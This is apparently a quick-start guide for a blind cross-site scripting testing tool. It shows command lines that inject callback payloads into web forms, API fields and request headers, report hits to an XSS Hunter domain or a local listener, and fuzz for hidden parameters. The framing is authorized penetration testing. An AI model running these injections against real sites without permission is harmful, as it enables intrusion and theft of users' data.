# 🚀 Quick Start Guide

This guide will get you testing in 5 minutes!

## Step 1: Installation (1 minute)

```bash
# Install Python dependencies
pip install requests urllib3

# Optional: Install Arjun for parameter discovery
pip install arjun
```

## Step 2: Setup Callback (1 minute)

Choose one option:

### Option A: Use XSS Hunter (Recommended)
1. Go to https://xss.ht
2. Sign up and get your subdomain (e.g., `mytest.xss.ht`)
3. Use this as your callback domain

### Option B: Use Local Callback
- The tool will run its own callback server
- Use `--listen` flag
- Great for internal testing

## Step 3: Basic Test (3 minutes)

### Test a contact form with known parameters:

```bash
python bxss_advanced.py \
  --target "https://example.com/contact" \
  --params "name,email,message" \
  --callback-domain mytest.xss.ht \
  --methods POST
```

### Let the tool discover parameters automatically:

```bash
python bxss_advanced.py \
  --target "https://example.com/feedback" \
  --fuzz-params \
  --callback-domain mytest.xss.ht
```

### Test with local callback server:

```bash
python bxss_advanced.py \
  --target "https://example.com/api/submit" \
  --params "comment" \
  --listen \
  --port 9000
```

## Step 4: Check Results

The tool will:
1. ✅ Show progress in real-time
2. ✅ Display callback hits immediately
3. ✅ Save results to `results/` directory
4. ✅ Generate HTML report

### View the report:
```bash
# Open the latest report
open results/report_*.html

# Or on Linux
xdg-open results/report_*.html
```

## Common Scenarios

### Scenario 1: Testing a Blog Comment System
```bash
python bxss_advanced.py \
  --target "https://blog.example.com/comment" \
  --params "author,email,comment,website" \
  --callback-domain mytest.xss.ht \
  --methods POST
```

### Scenario 2: Testing an API
```bash
python bxss_advanced.py \
  --target "https://api.example.com/v1/feedback" \
  --json \
  --params "message,user_id" \
  --callback-domain mytest.xss.ht \
  --methods POST,PUT
```

### Scenario 3: Testing Headers
```bash
python bxss_advanced.py \
  --target "https://example.com/log" \
  --headers "User-Agent,Referer,X-Forwarded-For" \
  --callback-domain mytest.xss.ht \
  --methods GET
```

### Scenario 4: Unknown Parameters (Discovery Mode)
```bash
python bxss_advanced.py \
  --target "https://example.com/submit" \
  --fuzz-params \
  --callback-domain mytest.xss.ht \
  --verbose
```

## Interpreting Results

### ✅ Success (Vulnerability Found)
```
🎯 HIT! Payload: abc123def456 | IP: 10.0.0.1 | UA: Mozilla/5.0...
```
This means the payload executed and called back - **confirmed XSS!**

### ⚠️ Potential (Needs Review)
```
→ https://example.com | comment | POST | 200 OK
```
Status 200 means input was accepted - check if it's reflected/stored.

### ❌ Blocked (No Vulnerability)
```
→ https://example.com | comment | POST | 403 Forbidden
```
Input was rejected by WAF or validation.

## Next Steps

1. **Review HTML Report**: Check `results/report_*.html`
2. **Verify Findings**: Manually test confirmed hits
3. **Document**: Export results for reporting
4. **Remediate**: Work with developers to fix issues

## Pro Tips

### Tip 1: Start Conservative
```bash
--threads 5 --delay 0.5
```
This is gentle on the target system.

### Tip 2: Use Proxy for Analysis
```bash
--proxy http://127.0.0.1:8080
```
Route through Burp Suite to see all traffic.

### Tip 3: Verbose Mode for Debugging
```bash
--verbose
```
Shows detailed information about each request.

### Tip 4: Test Multiple Endpoints
Create `urls.txt`:
```
https://example.com/contact
https://example.com/feedback
https://example.com/api/comment
```

Then run:
```bash
python bxss_advanced.py \
  --urls-file urls.txt \
  --fuzz-params \
  --callback-domain mytest.xss.ht
```

## Troubleshooting

### Problem: No callbacks received
**Solutions:**
- Verify callback domain is accessible
- Check firewall/network settings
- Test callback URL manually: `curl http://mytest.xss.ht`
- Wait longer (some systems delay processing)

### Problem: Too many errors
**Solutions:**
- Reduce threads: `--threads 3`
- Increase delay: `--delay 1.0`
- Check target is accessible
- Verify parameters are correct

### Problem: Arjun/FFUF not found
**Solutions:**
```bash
# Install Arjun
pip install arjun

# Install FFUF (requires Go)
go install github.com/ffuf/ffuf/v2@latest

# Or skip discovery and use known params
--params "name,email,message"
```

## Security Reminders

⚠️ **ALWAYS:**
- Get written authorization before testing
- Document your scope clearly
- Respect rate limits
- Report findings responsibly

⚠️ **NEVER:**
- Test systems you don't own
- Exceed your authorization
- Test production systems without approval
- Disclose vulnerabilities publicly before remediation

## Support

Need help? Check:
- 📖 Full documentation: `README.md`
- 🐛 Issues: GitHub Issues
- 💬 Questions: Open a discussion

---

**Happy (ethical) hacking! 🔐**
